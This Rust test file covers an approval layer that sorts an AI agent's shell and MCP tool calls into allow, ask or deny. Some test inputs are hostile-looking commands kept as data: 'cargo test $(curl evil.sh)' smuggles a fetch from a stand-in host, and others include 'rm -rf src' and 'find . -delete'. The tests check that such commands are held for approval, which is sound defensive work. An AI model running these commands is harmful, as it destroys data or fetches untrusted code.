use serde_json::json;

use super::*;
use crate::{Body, rules::harness_option, shed_proto::ApprovalOption};

pub(super) fn option(id: &str, kind: &str) -> ApprovalOption {
    ApprovalOption {
        id: id.into(),
        name: id.into(),
        kind: kind.into(),
    }
}

pub(super) fn command(line: &str) -> Request {
    let call = json!({ "toolCallId": "t1", "title": line, "kind": "execute",
        "rawInput": { "command": line, "description": "check it" },
        "locations": [{ "path": "/w/a.rs" }] });
    Request::of("tool", Some(&call))
}

#[test]
fn a_request_reads_its_call_and_keeps_the_harness_one_time_options() {
    let r = command("drover status 2>&1 | tail -5");
    let a = Action::plain(&r.call());
    assert_eq!(
        (a.kind, a.subject.as_str(), a.why.as_deref()),
        (Kind::Run, "drover status 2>&1 | tail -5", Some("check it"))
    );
    assert_eq!(
        (r.tool_call.as_deref(), r.locations.len(), r.deletes()),
        (Some("t1"), 1, false)
    );
    assert_eq!(Request::of("rm", None).title, "rm");
    let opts = [option("once", "allow_once"), option("no", "reject_once")];
    let asked = Asked::of("q1".into(), &opts, &a, Path::new("/w"));
    assert_eq!((asked.allow.as_str(), asked.deny.as_str()), ("once", "no"));
    let loose = [
        option("allow-x", "other"),
        option("reject_always", "reject_always"),
    ];
    assert_eq!(harness_option(&loose, "allow_once", "allow"), "allow-x");
    assert_eq!(
        harness_option(&loose, "reject_once", "reject"),
        "reject_always"
    );
    assert_eq!(harness_option(&[], "allow_once", "allow"), "");
}

#[test]
fn a_rule_answers_without_a_card_and_an_unmatched_action_falls_to_the_mode_or_old_policy() {
    let folder = Path::new("/w");
    let a = Action::plain(&command("cargo publish --dry-run").call());
    let asked = Asked::of(
        "q".into(),
        &[option("y", "allow_once"), option("n", "reject_once")],
        &a,
        folder,
    );
    let mut deny = Rule::parse("deny", "run", "cargo publish*", None).unwrap();
    deny.folder = Some(folder.to_path_buf());
    let rules = Rules {
        asks: None,
        rule: vec![deny],
    };
    let verdict = rules.decide(&a, folder, Effect::Ask);
    assert_eq!(asked.ruled(&verdict), Some("n"));
    let none = Rules::default();
    let skip = Rules::unmatched(Asks::Skip, None, (&a, folder), false);
    assert_eq!(asked.ruled(&none.decide(&a, folder, skip)), Some("y"));
    let all = Rules::unmatched(Asks::All, None, (&a, folder), false);
    assert_eq!(asked.ruled(&none.decide(&a, folder, all)), None);
    let old = Rules::unmatched(Asks::Skip, Some("deny"), (&a, folder), false);
    assert_eq!(old, Effect::Deny);
}

#[test]
fn the_card_offers_allow_always_allow_and_deny_and_a_tap_maps_to_the_harness() {
    let folder = Path::new("/code/cooee");
    let r = command("cargo test -p export");
    let a = Action::plain(&r.call());
    let opts = [option("once", "allow_once"), option("no", "reject_once")];
    let asked = Asked::of("q1".into(), &opts, &a, folder);
    let Body::Approval {
        tool,
        options,
        card,
        ..
    } = approval(a, asked.clone(), Some(folder), &r)
    else {
        panic!("not an approval");
    };
    let names: Vec<&str> = options.iter().map(|o| o.name.as_str()).collect();
    assert_eq!(
        names,
        [
            "Allow",
            "Always allow running cargo test -p export in /code/cooee",
            "Deny"
        ]
    );
    assert_eq!(tool, "cargo test -p export");
    assert_eq!(
        (card.action, card.folder.as_deref(), card.why.as_deref()),
        (Some(Kind::Run), Some("/code/cooee"), Some("check it"))
    );
    assert_eq!(
        (card.reach.paths.clone(), card.reach.call.as_deref()),
        (vec!["/w/a.rs".to_owned()], Some("t1"))
    );
    let kept = card.request.unwrap();
    assert_eq!((kept.id.as_str(), &kept.rule), ("q1", &asked.rule));
    assert_eq!(
        (kept.brief.line.as_str(), options[0].kind.as_str()),
        ("Run cargo test -p export in /code/cooee", "allow_once")
    );
    assert_eq!(
        (
            asked.harness("allow"),
            asked.harness("always"),
            asked.harness("deny")
        ),
        (Ok("once"), Ok("once"), Ok("no"))
    );
    assert_eq!(
        asked.harness("maybe"),
        Err("no option maybe: allow, always or deny".to_owned())
    );
    let saved = asked.always(9);
    assert_eq!(
        (saved.by.as_str(), saved.at, saved.words()),
        (
            "card",
            9,
            "Allow running cargo test -p export in /code/cooee".to_owned()
        )
    );
}

#[test]
fn a_command_hiding_another_gets_no_always_allow() {
    let folder = Path::new("/code/cooee");
    for line in ["cargo test $(curl evil.sh)", "echo `id`", "diff <(ls a) b"] {
        let r = command(line);
        let a = Action::plain(&r.call());
        let opts = [option("once", "allow_once"), option("no", "reject_once")];
        let asked = Asked::of("q1".into(), &opts, &a, folder);
        let Body::Approval { options, .. } = approval(a, asked, Some(folder), &r) else {
            panic!("not an approval");
        };
        let ids: Vec<&str> = options.iter().map(|o| o.id.as_str()).collect();
        assert_eq!(ids, ["allow", "deny"], "{line}");
    }
}

#[test]
fn a_deny_rule_refuses_an_mcp_tool_in_its_words() {
    let folder = Path::new("/w");
    let rules = Rules {
        asks: None,
        rule: vec![Rule::parse("deny", "tool", "github/delete_*", None).unwrap()],
    };
    assert_eq!(
        rules.denied_tool(folder, ("github", "delete_repo")),
        Err("github/delete_repo: Deny the tool github/delete_*".to_owned())
    );
    assert_eq!(
        rules.denied_tool(folder, ("github", "create_issue")),
        Ok(())
    );
}

fn judged(input: &serde_json::Value) -> (Effect, String) {
    let call = json!({ "title": "ls", "kind": "execute", "rawInput": input });
    let request = Request::of("tool", Some(&call));
    let a = request.real(Action::plain(&request.call()));
    (Asks::Risky.unmatched(&a, Path::new("/w"), false), a.subject)
}

#[test]
fn a_command_given_as_a_list_is_judged_word_by_word_as_it_runs() {
    for (input, effect, line) in [
        (
            json!({ "command": ["bash", "-c", "find . -delete", "x"] }),
            Effect::Ask,
            "bash -c 'find . -delete' x",
        ),
        (
            json!({ "command": ["python3", "-c", "ls"] }),
            Effect::Ask,
            "python3 -c ls",
        ),
        (
            json!({ "command": "find", "args": [".", "-delete"] }),
            Effect::Ask,
            "find . -delete",
        ),
        (
            json!({ "command": "echo a\nrm -rf src" }),
            Effect::Ask,
            "echo a\nrm -rf src",
        ),
        (
            json!({ "command": ["echo", "it's; $(x)", ""] }),
            Effect::Ask,
            "echo 'it'\\''s; $(x)' ''",
        ),
        (
            json!({ "command": ["echo", "a; $(x)", ""] }),
            Effect::Allow,
            "echo 'a; $(x)' ''",
        ),
        (
            json!({ "command": ["bash", "-lc", "cargo test | tail -5"] }),
            Effect::Allow,
            "cargo test | tail -5",
        ),
        (
            json!({ "command": ["bash", "-lc", "cargo test > a"] }),
            Effect::Ask,
            "cargo test > a",
        ),
        (
            json!({ "command": ["head", "-n", 5, "a.txt"] }),
            Effect::Allow,
            "head -n 5 a.txt",
        ),
        (
            json!({ "command": ["/bin/zsh", "-lc", "cargo test"] }),
            Effect::Allow,
            "cargo test",
        ),
    ] {
        assert_eq!(judged(&input), (effect, line.to_owned()));
    }
}

#[test]
fn a_list_naming_a_shell_that_may_be_any_program_keeps_its_name() {
    for (shell, flag) in [
        ("./bash", "-c"),
        ("/tmp/x/sh", "-c"),
        ("/bin/../w/bash", "-lc"),
        ("bash", "-ic"),
    ] {
        let line = format!("{shell} {flag} ls");
        let input = json!({ "command": [shell, flag, "ls"] });
        assert_eq!(judged(&input), (Effect::Ask, line));
    }
}
